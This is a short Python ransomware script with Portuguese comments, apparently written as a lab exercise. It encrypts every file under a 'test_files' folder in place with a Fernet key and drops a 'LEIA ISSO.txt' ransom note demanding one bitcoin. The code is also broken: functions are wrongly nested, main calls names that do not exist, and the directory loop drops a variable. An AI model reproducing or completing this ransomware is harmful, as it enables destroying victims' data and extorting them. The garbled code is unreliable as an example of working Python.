# Para esse exemplo de ransoawre foi criado uma pasta nomeada MALWARE, com um arquivo
# dados_confidencias.txt e um subpasta nomeada test_files contendo o arquivo senha.txt
#em seu interior, para executálo é necessario salvar e digitar no terminal ./ransoware.py

from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvar
def generate_key():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

    #2. Carregar a chave salva
    def carregar_chave():
        return open("chave.key", "rb").read()

    #3. Criptografar somente um arquivo
    def criptografar_arquivo(arquivo, chave):
        f = Fernet(chave)
        with open(arquivo, "rb") as file:
            dados = file.read()
        dados_encriptados = f.encrypt(dados)
        with open(arquivo, "wb") as file:
            file.write(dados_encriptados)


#4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):         
    lista = []
    for raiz, _,  in os.walk(diretorio):        
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereco e o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seud dados.\n")

#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    mensagem_resgate()  
    print("Ransomware executado! Os arquivos foram criptografados.")

if __name__ == "__main__":  
    main()




   

   





   





